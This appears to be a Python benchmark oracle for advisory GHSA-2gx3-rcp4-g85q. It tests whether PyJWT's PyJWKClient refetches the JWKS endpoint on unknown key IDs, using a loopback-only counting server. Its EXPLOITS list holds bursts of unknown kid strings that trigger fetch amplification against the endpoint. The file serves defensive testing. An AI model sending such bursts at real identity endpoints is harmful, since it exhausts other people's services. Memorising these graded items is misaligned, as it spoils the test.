"""GHSA-2gx3-rcp4-g85q: PyJWKClient.get_signing_key amplifies JWKS fetches on unknown kids.

On the vulnerable release every lookup of a kid that is not in the cached JWK Set
forces refresh=True, bypassing the cache and fetching the JWKS endpoint again,
even when the same unknown kid repeats while the cache is valid. The fix (2.14.0)
adds a 30 s cooldown after each successful fetch, so a burst of unknown kids causes
no extra fetches.

The oracle judges the effect: the number of JWKS fetches the library performs.
The endpoint is a real HTTP server bound to 127.0.0.1 in a daemon thread (loopback
only, no outside network) that counts every GET. One payload is a burst of lookups
against one fresh client (JWK Set cache on, lifespan 3600 s). Exploited when the
burst causes more than ALLOWED_FETCHES fetches (initial fetch plus one refresh).
"""

import base64
import hashlib
import http.server
import json
import os
import threading
import urllib.request

PAYLOAD_DESCRIPTION = (
    "a burst of key lookups against one freshly created PyJWKClient (JWK Set "
    "cache enabled, lifespan 3600s): either a list of kid strings, a single kid "
    'string, or an object {"kids": [str, ...]}. Each kid is passed in turn to '
    "PyJWKClient.get_signing_key(client, kid), as it would be after reading the kid "
    "from an incoming token's unverified header. The JWKS endpoint holds HS256 oct "
    'keys with kids "primary", "secondary", "2024-rotation", "key with spaces", '
    '"ünïcode-kid", "a/b..c", "0", "KID.with-Dots_and_underscores" (plus an '
    'encryption-only key "enc-only" that is not a signing key).'
)

BENIGN = [
    ["primary"],
    "secondary",
    ["primary", "primary", "secondary"],
    {"kids": ["primary", "2024-rotation", "primary"]},
    ["key with spaces"],
    ["ünïcode-kid"],
    ["a/b..c"],
    ["0"],
    ["KID.with-Dots_and_underscores", "primary"],
    ["primary", "secondary", "2024-rotation", "0", "a/b..c", "key with spaces"],
    ["2024-rotation", "2024-rotation", "2024-rotation", "2024-rotation"],
]

EXPLOITS = [
    ["attacker-unknown-kid-0", "attacker-unknown-kid-1", "attacker-unknown-kid-2",
     "attacker-unknown-kid-3", "attacker-unknown-kid-4", "attacker-unknown-kid-5"],
    ["same-unknown", "same-unknown", "same-unknown", "same-unknown",
     "same-unknown", "same-unknown"],
    {"kids": ["primary", "junk-a", "primary", "junk-b", "junk-c", "junk-d", "primary"]},
]

ALLOWED_FETCHES = 2
MAX_LOOKUPS = 200

_KIDS = [
    ("primary", "sig"),
    ("secondary", None),
    ("2024-rotation", "sig"),
    ("key with spaces", None),
    ("ünïcode-kid", None),
    ("a/b..c", None),
    ("0", None),
    ("KID.with-Dots_and_underscores", None),
    ("enc-only", "enc"),
]
_SIGNING_KIDS = {kid for kid, use in _KIDS if use in ("sig", None)}


def _k(kid):
    raw = hashlib.sha256(("fixture-secret:" + kid).encode("utf-8")).digest()
    return base64.urlsafe_b64encode(raw).decode("ascii").rstrip("=")


def _jwks_bytes():
    keys = []
    for kid, use in _KIDS:
        d = {"kty": "oct", "kid": kid, "k": _k(kid), "alg": "HS256"}
        if use:
            d["use"] = use
        keys.append(d)
    return json.dumps({"keys": keys}).encode("utf-8")


_JWKS = _jwks_bytes()
_LOCK = threading.Lock()
_STATE = {"fetches": 0, "last": 0, "server": None, "uri": None}


class _Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.0"

    def do_GET(self):
        with _LOCK:
            _STATE["fetches"] += 1
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(_JWKS)))
        self.end_headers()
        self.wfile.write(_JWKS)

    def log_message(self, *a):
        pass


def _ensure_server():
    if _STATE["server"] is not None:
        return _STATE["uri"]
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    srv.daemon_threads = True
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    port = srv.server_address[1]
    _STATE["server"] = srv
    _STATE["uri"] = "http://127.0.0.1:%d/.well-known/jwks.json" % port
    return _STATE["uri"]


def _no_proxy():
    for var in ("no_proxy", "NO_PROXY"):
        os.environ[var] = "127.0.0.1,localhost"
    try:
        urllib.request.install_opener(
            urllib.request.build_opener(urllib.request.ProxyHandler({}))
        )
    except Exception:
        pass


def _kids(payload):
    if isinstance(payload, dict):
        kids = payload.get("kids", payload.get("kid", []))
    else:
        kids = payload
    if not isinstance(kids, list):
        kids = [kids]
    out = []
    for k in kids[:MAX_LOOKUPS]:
        if isinstance(k, str) or k is None:
            out.append(k)
        else:
            out.append(json.dumps(k, sort_keys=True))
    return out


def setup(workdir):
    _no_proxy()
    uri = _ensure_server()
    return {"uri": uri, "workdir": workdir}


def invoke(func, ctx, payload):
    from jwt import PyJWKClient

    _no_proxy()
    ctx["uri"] = _ensure_server()
    with _LOCK:
        _STATE["fetches"] = 0
    client = PyJWKClient(ctx["uri"], cache_keys=False, cache_jwk_set=True,
                         lifespan=3600, timeout=10)
    lookups = []
    try:
        for kid in _kids(payload):
            try:
                key = func(client, kid)
                lookups.append([kid, "found:" + str(getattr(key, "key_id", None))])
            except Exception as e:  # unknown kid, or a guard refusing
                lookups.append([kid, "error:" + type(e).__name__])
    finally:
        with _LOCK:
            _STATE["last"] = _STATE["fetches"]
            _STATE["fetches"] = 0
    return {"lookups": lookups, "fetches": _STATE["last"]}


def exploited(ctx, payload, result):
    if not isinstance(result, dict):
        return False
    try:
        return int(result.get("fetches", 0)) > ALLOWED_FETCHES
    except (TypeError, ValueError):
        return False


def side_effect(ctx, payload):
    with _LOCK:
        n = max(_STATE.get("last", 0), _STATE.get("fetches", 0))
        _STATE["last"] = 0
        _STATE["fetches"] = 0
    return n > ALLOWED_FETCHES


def hostile(ctx, payload):
    unknown = [k for k in _kids(payload) if k not in _SIGNING_KIDS]
    return len(unknown) >= 2
